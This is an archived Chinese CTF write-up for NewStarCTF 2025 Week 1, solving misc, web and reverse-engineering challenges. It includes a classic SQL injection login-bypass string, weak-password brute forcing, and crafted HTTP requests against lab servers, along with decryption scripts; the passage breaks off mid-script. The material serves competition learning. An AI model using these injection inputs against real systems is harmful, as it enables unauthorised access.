---
title: NewStarCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/NewStarCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: NewStarCTF 2025 解题全记录，涵盖蓝屏日志分析、压缩包破解、零宽字符隐写、SQL 注入、PHP 代码审计、栈溢出、格式化字符串、shellcode、RSA 多素数分解、LCG 参数恢复、离散对数与置换群等 Web、Pwn、Reverse、Crypto、Misc
  各方向技术实战。
license: 版权归原作者所有
content_hash: sha256:34c7b93076cdfcdff2989d150ed7835a89663c938066651b9a003dc9d9278e29
---

> **原文标题**：NewStarCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/NewStarCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 每周都打了，但也没怎么打，打着玩的。misc 可能有点参考价值（其实也不多），其他的全是一坨（勿喷）。

# Week 1

## Misc

### 我不要革命失败

#### Challenge

> 小吉的机械革命笔记本又双叒叕蓝屏了！这次他不想再坐以待毙！他发来了他在C:\Windows\Minidump\的蓝屏文件，请你帮忙分析一下，让机革摆脱舍友的歧视。听说大伙看蓝屏日志都用的是WinDbg，操作也很简单，好像要敲什么!analyze -v?
>
> 【难度：简单】

#### Solution

在微软商店 [![“从 Microsoft Store 下载”按钮](./images/01.svg)](https://apps.microsoft.com/detail/WinDbg%20Preview/9PGJGD53TN86?launch=true&mode=mini "从 Microsoft Store 下载") 安装 `WinDbg`

在 `File` -> `Settings` -> `Debugging settings` -> `Default symbol path` 填写微软官方的符号服务器地址然后点击 OK：

text

```
1srv*c:\symbols*http://msdl.microsoft.com/download/symbols
```

输入题目描述中的命令：

text

```
1!analyze -v
```

1. 崩溃类型

   在日志的最上方，`!analyze -v` 的输出结果显示：

   text

   ```
   1*******************************************************************************
   2*                                                                             *
   3*                        Bugcheck Analysis                                    *
   4*                                                                             *
   5*******************************************************************************
   6
   7CRITICAL_PROCESS_DIED (ef)
   8        A critical system process died
   ```

   这里的 `CRITICAL_PROCESS_DIED` 就是蓝屏显示的终止代码的文字描述，“A critical system process died”是一种非常严重的错误，Windows 为了保护自身会立刻蓝屏
2. 故障进程

   继续向下看日志可以找到好几个地方指明了是哪个进程出了问题：

   text

   ```
   1PROCESS_NAME:  svchost.exe
   ```

   还有一行更具体的：

   text

   ```
   1CRITICAL_PROCESS:  svchost.exe
   ```

   这说明导致这次蓝屏的关键进程就是 `svchost.exe`

#### FLAG

flag

```
🚩flag{CRITICAL_PROCESS_DIED_svchost.exe}
```

### MISC城邦-压缩术

#### Challenge

> 欢迎挑战者们来到压缩术的考验关卡，本关考察压缩术的综合使用，请挑战者们通过6位密码门开始挑战吧！(要想使用压缩术，请先念咒语”abcd…xyz0123…789”)
>
> 【难度：简单】

#### Solution

`6位密码门` 说明密码长度为 6，`abcd...xyz0123...789` 意味着密码范围是小写英文字母和数字

![NewStarCTF2025-1](./images/02.webp)

根据提示爆破得到压缩密码是 `ns2025`，得到提示：

text

```
1恭喜你，通过了第一道考验，请用其他压缩魔法打开下一扇门吧！（下一扇门明明没有密码，为什么还是要输入密码呢？）
```

显然是伪加密，用随波逐流修复一下，解压

这个 `key.txt` 和压缩包里面的 `key.txt` 是一模一样的，很基础的明文攻击

#### FLAG

flag

```
🚩flag{You_have_mastered_the_zip_magic!}
```

### EZ_fence

#### Challenge

> rar发现一张残缺的照片竟然需要4颗钉子才能钉住，照片里面似乎藏着秘密。
>
> 【难度：简单】

#### Solution

图片文件尾藏了一个 rar 文件，先提取，发现要密码

图片内的文字是：

text

```
1rdh9zfwzSgoVA7GWtLPQJK=vwuZvjhvPyyvjnMWoSotB
```

修复图片宽高后在下方出现以下文字：

text

```
18426513709qazwsxedcrfvtgbyhnujmikop1QWSAERFDTYHGUIKJOPLMNBVCXZ-_
```

![NewStarCTF2025-2](./images/03.webp)

如图得到压缩包的解压密码

text

```
1New5tar_zjuatrojee1mage5eed77yo#
```

解压缩拿到 flag

#### FLAG

flag

```
🚩flag{y0u_kn0w_ez_fence_tuzh0ng}
```

### OSINT-天空belong

#### Challenge

> OSINT是指通过公开可获取的信息源收集、分析和利用数据从互联网中提取有价值的信息，并最终将其转化为可操作的情报。
>
> 请挑战者们通过OSINT技术，获取你想要的信息吧！flag格式：flag{航班号_当前已经经过的省会城市名称(**市)_所拍摄设备制造商}
>
> 【难度：简单】

#### Solution

先查图片的 exif 信息

text

```
1ExifTool Version Number         : 13.25
2File Name                       : OSINT-天空belong.jpg
3Directory                       : E:/Desktop
4Warning                         : FileName encoding must be specified [x2]
5File Size                       : 418 kB
6File Modification Date/Time     : 2025:08:24 18:02:45+08:00
7File Access Date/Time           : 2025:10:02 00:53:34+08:00
8File Creation Date/Time         : 2025:08:24 18:02:45+08:00
9File Permissions                : -r--r--r--
10File Type                       : JPEG
11File Type Extension             : jpg
12MIME Type                       : image/jpeg
13Exif Byte Order                 : Big-endian (Motorola, MM)
14Make                            : Xiaomi
15Orientation                     : Rotate 90 CW
16Modify Date                     : 2025:08:17 15:03:47
17GPS Latitude Ref                : Unknown ()
18GPS Speed                       : undef
19GPS Altitude Ref                : Above Sea Level
20GPS Processing Method           :
21GPS Speed Ref                   : Unknown ()
22GPS Longitude Ref               : Unknown ()
23GPS Time Stamp                  : 00:00:00
24GPS Date Stamp                  :
25Y Resolution                    : 72
26X Resolution                    : 72
27Camera Model Name               : Xiaomi 15
28Y Cb Cr Positioning             : Centered
29Exif Version                    : 0230
30Aperture Value                  : 1.6
31Scene Type                      : Directly photographed
32Exposure Compensation           : 0
33Exposure Program                : Program AE
34Color Space                     : sRGB
35Max Aperture Value              : 1.6
36Exif Image Height               : 1080
37ISO Speed                       : 50
38Brightness Value                : 8.65
39Date/Time Original              : 2025:08:17 15:03:47
40Flashpix Version                : 0100
41Sub Sec Time Original           : 472
42White Balance                   : Auto
43Interoperability Index          : R98 - DCF basic file (sRGB)
44Interoperability Version        : 0100
45Exposure Mode                   : Auto
46Exposure Time                   : 1/4059
47Offset Time                     : +08:00
48Flash                           : Off, Did not fire
49Sub Sec Time                    : 472
50F Number                        : 1.6
51Exif Image Width                : 1920
52ISO                             : 50
53Components Configuration        : Y, Cb, Cr, -
54Focal Length In 35mm Format     : 23 mm
55Sub Sec Time Digitized          : 472
56Create Date                     : 2025:08:17 15:03:47
57Shutter Speed Value             : 1/4056
58Metering Mode                   : Center-weighted average
59Focal Length                    : 6.5 mm
60Sensitivity Type                : ISO Speed
61Offset Time Original            : +08:00
62Scene Capture Type              : Standard
63Light Source                    : D65
64Sensing Method                  : Not defined
65Resolution Unit                 : inches
66Xiaomi Model                    : Xiaomi 15
67Compression                     : JPEG (old-style)
68Thumbnail Offset                : 1478
69Thumbnail Length                : 4709
70Image Width                     : 1920
71Image Height                    : 1080
72Encoding Process                : Baseline DCT, Huffman coding
73Bits Per Sample                 : 8
74Color Components                : 3
75Y Cb Cr Sub Sampling            : YCbCr4:2:0 (2 2)
76Aperture                        : 1.6
77Image Size                      : 1920x1080
78Megapixels                      : 2.1
79Scale Factor To 35 mm Equivalent: 3.5
80Shutter Speed                   : 1/4059
81Create Date                     : 2025:08:17 15:03:47.472
82Date/Time Original              : 2025:08:17 15:03:47.472+08:00
83Modify Date                     : 2025:08:17 15:03:47.472+08:00
84Thumbnail Image                 : (Binary data 4709 bytes, use -b option to extract)
85GPS Date/Time                   :  00:00:00Z
86GPS Latitude                    :
87GPS Longitude                   :
88Circle Of Confusion             : 0.009 mm
89Field Of View                   : 76.1 deg
90Focal Length                    : 6.5 mm (35 mm equivalent: 23.0 mm)
91Hyperfocal Distance             : 3.10 m
92Light Value                     : 14.4
```

从 exif 信息中得到的有用信息是：拍摄设备制造商是 `Xiaomi`，拍摄时间是 `2025:08:17 15:03:47`

图片是机翼的照片，上面泄露了这架飞机的国籍注册号 `B-7198`，可以在在线网站上查询到这台飞机在 2025 年 8 月 17 日下午 3 点时的飞行状况：[B-7198 Flight Tracking and History 17-Aug-2025 (TNA / ZSJN-CSX / ZGHA) - FlightAware](https://www.flightaware.com/live/flight/B7198/history/20250817/0530Z/ZSJN/ZGHA)

这趟飞机的航班号是 `UQ3574`，起飞时间是 01:37PM，计算得到在 03:03PM 时已经起飞了 1h26min，拖动一下时间进度条就能看到当时飞机的位置了

![NewStarCTF2025-3](./images/04.webp)

飞机在湖北省上空，省会是 `武汉市`

#### FLAG

flag

```
🚩flag{UQ3574_武汉市_Xiaomi}
```

### 前有文字，所以搜索很有用

#### Challenge

> 欢迎来到文字的世界！这里的字符，要么以你未曾想象过的方式排列，要么你根本都“看”不见。但是没有关系，这里是线上赛，我们不断网，尽情冲浪吧！（ps：因为出题人fanbing，track2的隐藏数据 并 没 有 被 压 缩，请不要“-C”)
>
> 【难度：困难】

#### Solution

**Track 1:fL4g已经被挤在中间了**

text

```
1零宽度空格符 (zero-width​​​​‎‎​ space) \u200B : 用于较长单词的换行分隔
2
3零宽度非断空格符 (zero width no-break space) \uFEFF : 用于阻止特定位置的换行分隔
4 ​​​​﻿‌﻿
5零宽度连字符 (zero-width joiner) \u200​​​​﻿﻿​D : 用于阿拉伯文与印度语系等文字中，使不会发生连字的字符间产生连字效果
6 ​​​​﻿​﻿
7零宽度断字符 ​​​​‎‎​(zero-width non-joiner​​​​‍​‌) \u200C :​​​​﻿‎‌ 用于阿拉伯文，德文，印度语系等文字中，阻止会发生连字的字符间的连字效果
8​​​​‍​‎
9左至右符​​​​‎﻿‎ (left-to​​​​‍​‌-right mark) \u200E : 用于在混合文字方向的多种语言文本中（例：混合左至右书写的英语与右至左书写的希伯来语），规定排版文字书写方向为左至右​​​​‎‍‌​​​​﻿​‍
```

零宽字符隐写+base64解码

![NewStarCTF2025-4](./images/05.webp)

`flag{you_`

**Track 2:咏雪**

`这简直就是在fxxk我的brain.txt` 内容如下

text

```
1here's key
2+++++ ++++[ ->+++ +++++ +<]>+ +++++ +++++ +++++ +.<++ ++[-> ++++< ]>.<+
3+++[- >---- <]>-. +++++ +++.+ ++++. ----- ---.< +++[- >+++< ]>+++ +++.<
4++++[ ->--- -<]>- -.+++ +++++ .--.< +++[- >+++< ]>+.< +++[- >---< ]>---
5.++++ ++++. ..... <+++[ ->--- <]>-- .<
```

brainfuck 解码得到 `brainfuckisgooooood`

`咏雪.docx` 如下

![NewStarCTF2025-5](./images/06.webp)

联想到前面给出了 key `brainfuckisgooooood` 很容易想到是 snow 隐写，把全部内容提出来放到 `咏雪.txt` 然后用工具提取（注意这里由于出题人没压缩所以不用加 -C 参数）

text

```
1snow.exe -p "brainfuckisgooooood" 咏雪.txt
2----- ...- ...-- .-. -.-. ....- -- . ..--.-
```

解摩斯电码

`0V3RC4ME_`

**Track 3:谁多谁少，一算便知**

附件太长我就不粘了，思路是提取出字符表然后统计各个字符的出现次数，最后根据字符出现的次数从高到低排序

python

```python
1import collections
2
3filename = "谁多谁少，一算便知.txt"
4
5# 使用 with 语句读取文件全部内容
6with open(filename, 'r', encoding='utf-8') as file:
7    content = file.read()
8
9# --- 1. 提取字符表 ---
10character_table = sorted(list(set(content)))
11print(f"字符表 (共 {len(character_table)} 种):")
12print(''.join(character_table))
13print("-" * 30)
14
15# --- 2. 统计每个字符的个数 ---
16char_counts = collections.Counter(content)
17
18# --- 3. 打印结果 (按数量从高到低排序) ---
19print("统计结果:")
20
21# 定义特殊空白字符的可读性表示
22special_char_map = {
23    '\n': r'\n (换行)',
24    ' ':  '  (空格)',
25    '\t': r'\t (制表符)'
26}
27
28for char, count in char_counts.most_common():
29    display_char = special_char_map.get(char, char)
30    print(f"{display_char}:{count}")
```

text

```
1字符表 (共 95 种):
2 !"#$%&'()*+,-./0123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\]^_`abcdefghijklmnopqrstuvwxyz{|}~
3------------------------------
4统计结果:
5c:1500
6H:1450
7@:1400
81:1350
9L:1300
10e:1250
11n:1200
12G:1150
133:1100
14s:1050
15}:1000
16w:659
17!:648
18i:637
19V:635
20F:632
21K:631
22Q:631
23A:629
24.:627
25v:627
269:626
27d:625
28;:625
29&:622
30]:621
31m:619
32Y:619
33>:619
34h:618
35t:617
365:613
37):612
38k:612
39#:610
406:608
41r:607
42T:607
43u:606
44C:605
454:605
460:601
47J:601
48x:600
49Z:599
50::598
51E:597
52M:597
53<:597
54q:597
55z:596
56o:596
57P:594
58/:594
59U:594
60":594
61b:593
62+:593
63|:592
64p:592
65B:591
66{:591
67y:590
68$:590
69?:588
707:587
71a:585
72%:584
73  (空格):584
74*:583
75~:582
76,:581
77-:579
78^:579
79[:579
80l:577
812:576
82_:575
83(:573
84R:573
85f:571
86\:571
87':566
88O:565
89W:563
90=:560
91`:559
92g:557
93I:557
948:556
95X:556
96D:556
97S:553
98j:547
99N:539
```

`cH@1LenG3s}`

#### FLAG

flag

```
🚩flag{you_0V3RC4ME_cH@1LenG3s}
```

## Web

### multi-headach3

#### Challenge

> 什么叫机器人控制了我的头？
>
> 【难度：简单】

#### Solution

访问 `/` 得到：

text

```
1Hello!
2Today is 2025/10/01
3
4welcome to my first website!
5
6ROBOTS is protecting this website!
7But... Why my head is so painful???!!!
```

接着访问 `/robots.txt` 得到：

text

```
1User-agent: *
2Disallow: /hidden.php
```

接着访问 `/hidden.php` 重定向回了 `/index.php`，curl 看看

text

```
1curl -I https://eci-2zehy0lhdsvatd41dope.cloudeci1.ichunqiu.com/hidden.php
2HTTP/1.1 302 Found
3Date: Wed, 01 Oct 2025 18:50:23 GMT
4Content-Type: text/html
5Connection: keep-alive
6X-Powered-By: PHP/5.5.9-1ubuntu4.29
7Set-Cookie: found_hidden=1
8Fl4g: flag{30eb463a-688d-4087-8a14-430cb8987bce}
9Location: /index.php
```

#### FLAG

flag

```
🚩flag{30eb463a-688d-4087-8a14-430cb8987bce}
```

### strange_login

#### Challenge

> 我当然知道1=1了！？
>
> 【难度：简单】

#### Solution

明显是 SQL 注入，还是最简单那种，用户名填 `admin' OR '1'='1`，密码随便

#### FLAG

flag

```
🚩flag{00289c2c-3579-48a9-ba55-369cc187c87b}
```

### 黑客小W的故事（1）

#### Challenge

> NewStar 的赛场上，小 W 被传送到了一个到处都是虫子的王国，在这里寻觅许久之后，他发现只有学会剑技（HTTP 协议）才能够离开这里。
>
> 【难度：中等】

#### Solution

抓包看看，直接POST `/hunt`，payload 填大点，在控制台发个包试试看

js

```js
1const url = '/hunt';
2const payload = {count: 99};
3
4fetch(url, {
5    method: 'POST',
6    headers: {'Content-Type': 'application/json'},
7    body: JSON.stringify(payload)
8})
9.then(response => {
10    if (!response.ok) {
11        throw new Error('Network response was not ok: ' + response.status);
12    }
13    return response.json();
14})
15.then(data => {
16    console.log(data);
17})
18.catch(error => {
19    console.error(error);
20});
```

返回了 `{"NextLevel":"/Level2_mato"}`，跳转到第二关

根据下面的提示得知要访问 `/talkToMushroom?shipin=mogubaozi`，交谈后又知道要用 POST 方法（参数 `guding` 在上一段对话中提到过），还是在控制台发包

js

```js
1fetch('/talkToMushroom?shipin=mogubaozi', {
2    method: 'POST',
3    headers: {
4        'Content-Type': 'application/x-www-form-urlencoded',
5    },
6    body: 'say=guding'
7})
8.then(response => response.text())
9.then(data => {
10    console.log(data);
11});
```

得到新的提示 `这样吧，你用 DELETE 的方法把我身上的虫子(chongzi)都弄掉，我就把骨钉给你`，还是在控制台发包

js

```js
1fetch('/talkToMushroom?shipin=mogubaozi', {
2    method: 'DELETE',
3    headers: {
4        'Content-Type': 'application/x-www-form-urlencoded',
5    },
6    body: 'shipin=chongzi'
7})
8.then(response => response.text())
9.then(data => {
10    console.log(data);
11});
```

再回复一次要骨钉

js

```js
1fetch('/talkToMushroom?shipin=mogubaozi', {
2    method: 'POST',
3    headers: {
4        'Content-Type': 'application/x-www-form-urlencoded',
5    },
6    body: 'say=guding'
7})
8.then(response => response.text())
9.then(data => {
10    console.log(data);
11});
```

得到回复 `你已经帮我把虫子弄掉了，我把骨钉给你吧，你可以回去找那个大家伙了（/Level2_END）`，根据提示跳转到 `/Level2_END`

改 UA 头，`CycloneSlash` -> `CycloneSlash/1.0` -> `CycloneSlash/2.0` -> `CycloneSlash/2.0 DashSlash/1.0` -> `CycloneSlash/2.0 DashSlash/5.0`

然后在 `/Level4_Sly` 得到 flag

#### FLAG

flag

```
🚩flag{9a254a84-22bd-4cd2-bfea-b4d608075239}
```

### 宇宙的中心是php

#### Challenge

> 所有光线都逃不出去…但我知道这不会难倒你的
>
> （本题下发后，请通过http访问相应的ip和port，例如 nc ip port ，改为[http://ip:port/）](http://ip:port/%EF%BC%89)
>
> 【难度：简单】

#### Solution

`F12` 找到 `s3kret.php`，然后访问，给出了下面的代码：

php

```php
1<?php
2highlight_file(__FILE__);
3include "flag.php";
4if(isset($_POST['newstar2025'])){
5    $answer = $_POST['newstar2025'];
6    if(intval($answer)!=47&&intval($answer,0)==47){
7        echo $flag;
8    }else{
9        echo "你还未参透奥秘";
10    }
11}
```

在控制台发包：

js

```js
1fetch('', {
2    method: 'POST',
3    headers: {
4        'Content-Type': 'application/x-www-form-urlencoded',
5    },
6    body: 'newstar2025=057'
7})
8.then(response => response.text())
9.then(data => {
10    console.log(data);
11});
```

在最底下得到 flag

#### FLAG

flag

```
🚩flag{75fd9c81-19d0-4a01-951b-d5d45aa2fc9c}
```

### 我真得控制你了

#### Challenge

> 小小web还不是简简单单？什么？你拿不下来？那我得好好控制控制你了哈
>
> 【难度：中等】

#### Solution

删一下拦截的元素然后按下按钮跳转到 `/weak_password.php`

弱口令爆破，账密是 `admin/111111`，下一关来到了 `/portal.php`

拿到源码：

php

```php
1<?php
2error_reporting(0);
3
4function generate_dynamic_flag($secret) {
5    return getenv("ICQ_FLAG") ?: 'default_flag';
6}
7
8
9if (isset($_GET['newstar'])) {
10    $input = $_GET['newstar'];
11
12    if (is_array($input)) {
13        die("恭喜掌握新姿势");
14    }
15
16
17    if (preg_match('/[^\d*\/~()\s]/', $input)) {
18        die("老套路了，行不行啊");
19    }
20
21
22    if (preg_match('/^[\d\s]+$/', $input)) {
23        die("请输入有效的表达式");
24    }
25
26    $test = 0;
27    try {
28        @eval("\$test = $input;");
29    } catch (Error $e) {
30        die("表达式错误");
31    }
32
33    if ($test == 2025) {
34        $flag = generate_dynamic_flag($flag_secret);
35        echo "<div class='success'>拿下flag！</div>";
36        echo "<div class='flag-container'><div class='flag'>FLAG: {$flag}</div></div>";
37    } else {
38        echo "<div class='error'>大哥哥泥把数字算错了: $test ≠ 2025</div>";
39    }
40} else {
41    ?>
42<?php } ?>
```

审计代码可以知道参数 `newstar` 要满足以下条件：

> 1. 计算结果是 2025
> 2. 只使用允许的字符：数字、*, /, ~, (), 空格
> 3. 不能只包含数字和空格

随便构造一个满足条件的等式就行 `/portal.php?newstar=2025/1`

#### FLAG

flag

```
🚩flag{fad9d5bf-245e-4035-bc19-6da7bf63090f}
```

### 别笑，你也过不了第二关

#### Challenge

> 不是哥们，说白了你有啥实力啊，
>
> 过关不是简简单单
>
> 【难度：简单】

#### Solution

控制台改变量就行，改两次就过了

text

```
1score = 9999999;
```

#### FLAG

flag

```
🚩flag{e466e3ec-c40e-4f61-a2cb-4bcbfdb6e3f0}
```

## Reverse

### Strange Base

#### Challenge

> 奇怪？这base64为什么不能一把梭了？
>
> 【难度：中等】

#### Solution

c

```c
1__int64 __fastcall main()
2{
3  int binlength; // eax
4  size_t Size; // rax
5  char enc[48]; // [rsp+20h] [rbp-90h] BYREF
6  unsigned __int8 output[48]; // [rsp+50h] [rbp-60h] BYREF
7  unsigned __int8 input[48]; // [rsp+80h] [rbp-30h] BYREF
8
9  _main();
10  memset(input, 0, sizeof(input));
11  memset(output, 0, sizeof(output));
12  puts_0("It's time to show your flag to me~~~");
13  strcpy(enc, "T>6uTqOatL39aP!YIqruyv(YBA!8y7ouCa9=");
14  scanf_s("%s", input);
15  binlength = strlen((const char *)input);
16  base64_encode(input, (char *)output, binlength);
17  Size = strlen(enc);
18  if ( !memcmp_0(output, enc, Size) )
19    printf("Oh! You're awesome!!!");
20  else
21    puts_0("Wrong!");
22  return 0;
23}
```

打开一眼看到密文 `T>6uTqOatL39aP!YIqruyv(YBA!8y7ouCa9=`，接下来看加密函数 `base64_encode`

c

```c
1char *__cdecl base64_encode(const unsigned __int8 *bindata, char *base64, int binlength)
2{
3  int j_1; // eax
4  int v4; // eax
5  int ja_1; // eax
6  int v6; // eax
7  int v7; // eax
8  unsigned __int8 current; // [rsp+7h] [rbp-9h]
9  unsigned __int8 currenta; // [rsp+7h] [rbp-9h]
10  int j; // [rsp+8h] [rbp-8h]
11  int ja; // [rsp+8h] [rbp-8h]
12  int jb; // [rsp+8h] [rbp-8h]
13  int i; // [rsp+Ch] [rbp-4h]
14
15  i = 0;
16  j = 0;
17  while ( i < binlength )
18  {
19    j_1 = j;
20    ja = j + 1;
21    base64[j_1] = aHelloACrqzyB4s[(bindata[i] >> 2) & 0x3F];
22    current = (16 * bindata[i]) & 0x30;
23    if ( binlength <= i + 1 )
24    {
25      base64[ja] = aHelloACrqzyB4s[current];
26      base64[ja + 1] = 61;
27      v4 = ja + 2;
28      j = ja + 3;
29      base64[v4] = 61;
30      break;
31    }
32    ja_1 = ja;
33    jb = ja + 1;
34    base64[ja_1] = aHelloACrqzyB4s[(bindata[i + 1] >> 4) | current];
35    currenta = (4 * bindata[i + 1]) & 0x3C;
36    if ( binlength <= i + 2 )
37    {
38      base64[jb] = aHelloACrqzyB4s[currenta];
39      v6 = jb + 1;
40      j = jb + 2;
41      base64[v6] = 61;
42      break;
43    }
44    base64[jb] = aHelloACrqzyB4s[(bindata[i + 2] >> 6) | currenta];
45    v7 = jb + 1;
46    j = jb + 2;
47    base64[v7] = aHelloACrqzyB4s[bindata[i + 2] & 0x3F];
48    i += 3;
49  }
50  base64[j] = 0;
51  return base64;
52}
```

定位到自定义表 `aHelloACrqzyB4s`

text

```
1.rdata:0000000140004000 aHelloACrqzyB4s db 'HElLo!A=CrQzy-B4S3|is',27h,'waITt1ng&Y0u^{/(>v<)*}GO~256789pPqWXV'
2.rdata:0000000140004000                                         ; DATA XREF: base64_encode+41↑o
3.rdata:0000000140004000                                         ; base64_encode+8C↑o ...
4.rdata:000000014000403B                 db 'KJNMF',0
```

拼接得到 `HElLo!A=CrQzy-B4S3|is'waITt1ng&Y0u^{/(>v<)*}GO~256789pPqWXV KJNM`

编写解密脚本

python

```python
1def base64_decode(encoded_str, alphabet):
2    # 1. 创建解码映射
3    decode_map = {char: index for index, char in enumerate(alphabet)}
4
5    # 2. 处理填充字符 '='
6    padding_count = encoded_str.count('=')
7    if padding_count > 0:
8        encoded_str = encoded_str[:-padding_count]
9
10    # 3. 将密文转换为二进制字符串
11    binary_str = ""
12    for char in encoded_str:
13        index = decode_map[char]
14        binary_str += format(index, '06b')
15
16    # 4. 移除因填充而产生的多余二进制位
17    if padding_count == 1:
18        binary_str = binary_str[:-2]
19    elif padding_count == 2:
20        binary_str = binary_str[:-4]
21
22    # 5. 将二进制字符串按8位一组转换为字节
23    decoded_bytes = bytearray()
24    for i in range(0, len(binary_str), 8):
25        byte_chunk = binary_str[i:i+8]
26        if len(byte_chunk) == 8:
27            decoded_bytes.append(int(byte_chunk, 2))
28
29    # 6. 将字节数组解码为字符串
30    return decoded_bytes.decode('utf-8', errors='ignore')
31
32table = "HElLo!A=CrQzy-B4S3|is'waITt1ng&Y0u^{/(>v<)*}GO~256789pPqWXV KJNM"
33cipher = "T>6uTqOatL39aP!YIqruyv(YBA!8y7ouCa9="
34flag = base64_decode(cipher, table)
35print(flag)
```

#### FLAG

flag

```
🚩flag{Wh4t_a_cra2y_8as3!!!}
```

### X0r

#### Challenge

> no xor，no encrypt.
>
> 【难度：签到】

#### Solution

c

```c
1int __fastcall main(int argc, const char **argv, const char **envp)
2{
3  char Str2[32]; // [rsp+20h] [rbp-60h] BYREF
4  _BYTE v5[16]; // [rsp+40h] [rbp-40h]
5  char Str[36]; // [rsp+50h] [rbp-30h] BYREF
6  int i_1; // [rsp+74h] [rbp-Ch]
7  int j; // [rsp+78h] [rbp-8h]
8  int i; // [rsp+7Ch] [rbp-4h]
9
10  _main();
11  puts_0("Please input your flag: ");
12  scanf("%25s", Str);
13  i_1 = strlen(Str);
14  if ( i_1 == 24 )
15  {
16    for ( i = 0; i < i_1; ++i )
17    {
18      if ( i % 3 )
19      {
20        if ( i % 3 == 1 )
21          Str[i] ^= 0x11u;
22        else
23          Str[i] ^= 0x45u;
24      }
25      else
26      {
27        Str[i] ^= 0x14u;
28      }
29    }
30    v5[0] = 19;
31    v5[1] = 19;
32    v5[2] = 81;
33    for ( j = 0; j < i_1; ++j )
34      Str[j] ^= v5[j % 3];
35    strcpy(Str2, "anu`ym7wKLl$P]v3q%D]lHpi");
36    if ( !strcmp(Str, Str2) )
37      puts_0("Right flag!");
38    else
39      puts_0("Wrong flag!");
40    return 0;
41  }
42  else
43  {
44    puts_0("Wrong flag length!");
45    return 0;
46  }
47}
```

编写解题脚本

python

```python
1cipher = "anu`ym7wKLl$P]v3q%D]lHpi"
2target = bytearray(cipher, 'ascii')
3
4key1 = [0x14, 0x11, 0x45]
5key2 = [0x13, 0x13, 0x51]
6
7intermediate = bytearray(24)
8
9for i in range(24):
10    intermediate[i] = target[i] ^ key2[i % 3]
11
12flag = bytearray(24)
13
14for i in range(24):
15    flag[i] = intermediate[i] ^ key1[i % 3]
16
17print(flag.decode('ascii'))
```

#### FLAG

flag

```
🚩flag{y0u_Kn0W_b4s1C_xOr}
```

### Puzzle

#### Challenge

> 咦？存在于这个程序中的flag貌似被人打碎了。你能找到flag的碎片并拼凑出完整的flag吗？
>
> 【难度：简单】

#### Solution

**part1：Puzzle_Challenge 组合出的字符串**

- 反编译 `Puzzle_Challenge(0x1400014ef)`：

  text

  ```
  1Source = "Do_";
  2Y0u_ = "Y0u_";
  3strcpy(Destination, "Do_");
  4strcat(Destination, Y0u_);
  ```
- `part1 = "Do_Y0u_"`

**part2：提示的函数名**

- 反编译 `Like_7his_Jig(0x140001450)`：
  - 文本：“You found the second part of the flag—The function name.”
- `part2 = "Like_7his_Jig"`

**part3：异或还原的数据**

- 反编译 `Its_about_part3(0x14000147d)`：

  text

  ```
  1for (i = 0; i < 8; ++i)
  2  v1[i] = __data_start__[i] ^ 0xAD;
  ```
- 定位符号：`__data_start__ @ 0x140003000`
- 读取前 8 字节：

  text

  ```
  1de ed da f2 dd d8 d7 d7
  ```
- XOR 计算（逐字节 ^ 0xAD）：

  text

  ```
  1de ^ ad = 73  ('s')
  2ed ^ ad = 40  ('@')
  3da ^ ad = 77  ('w')
  4f2 ^ ad = 5f  ('_')
  5dd ^ ad = 70  ('p')
  6d8 ^ ad = 75  ('u')
  7d7 ^ ad = 7a  ('z')
  8d7 ^ ad = 7a  ('z')
  ```
- `part3 = "s@w_puzz"`

**part4：main 中的“奇怪字符串”**

- 反编译 `main(0x140001543)`：
  - 直接打印字符串表中的提示与格式
- 在字符串表中发现：`"1e_Gam3" @ 0x140004000`
- `part4 = "1e_Gam3"`

#### FLAG

flag

```
🚩flag{Do_Y0u_Like_7his_Jigs@w_puzz1e_Gam3}
```

### EzMyDroid

#### Challenge

> 普普通通的安卓逆向，请准备好Jadx
>
> 【难度：简单】

#### Solution

![NewStarCTF2025-6](./images/07.webp)

#### FLAG

flag

```
🚩flag{@_g00d_st@r7_f0r_ANDROID}
```

### plzdebugme

#### Challenge

> 动态调试是学习逆向必不可少的一部分:)
>
> 【难度：中等】

#### Solution

gpt 一把梭大法

python

```python
1from Crypto.Cipher import AES
2
3# Data from IDA (32 bytes ciphertext)
4ciphertext = bytes([
5    0x1a, 0x90, 0x75, 0xeb, 0x0f, 0xe0, 0xde, 0xdf,
6    0x26, 0xb9, 0x1e, 0xda, 0x06, 0xd7, 0xc2, 0xa5,
7    0xc8, 0x09, 0xfb, 0x46, 0xd7, 0x8c, 0x11, 0x17,
8    0x4a, 0x39, 0x25, 0x59, 0xa0, 0xf1, 0xd6, 0x30
9])
10
11# RC4 key "Wow"
12rc4_key = b"Wow"
13
14def rc4_crypt(key: bytes, data: bytes) -> bytes:
15    # KSA
16    S = list(range(256))
17    j = 0
18    keylen = len(key)
19    for i in range(256):
20        j = (j + S[i] + key[i % keylen]) & 0xFF
21        S[i], S[j] = S[j], S[i]
22    # PRGA
23    i = j = 0
24    out = bytearray()
25    for b in data:
26        i = (i + 1) & 0xFF
27        j = (j + S[i]) & 0xFF
28        S[i], S[j] = S[j], S[i]
29        K = S[(S[i] + S[j]) & 0xFF]
30        out.append(b ^ K)
31    return bytes(out)
32
33# AES key (two qwords written to memory in little-endian)
34key = bytes([
35    0x2B, 0x7E, 0x15, 0x16, 0x28, 0xAE, 0xD2, 0xA6,  # from 0xA6D2AE2816157E2B
36    0xAB, 0xF7, 0x97, 0x75, 0x46, 0x41, 0x11, 0x00   # from 0x001141467597F7AB (zero-padded)
37])
38
39iv = bytes([
40    0x11, 0x45, 0x14, 0x11, 0x45, 0x14, 0x11, 0x45,  # from 0x4511144511144511
41    0x14, 0x11, 0x45, 0x14, 0x11, 0x45, 0x14, 0x11   # from 0x1114451114451114
42])
43
44# Pipeline: RC4 -> AES-128-CBC decrypt -> XOR 0x26
45rc4_out = rc4_crypt(rc4_key, ciphertext)
46aes = AES.new(key, AES.MODE_CBC, iv)
47aes_plain = aes.decrypt(rc4_out)
48flag = bytes(b ^ 0x26 for b in aes_plain)
49
50
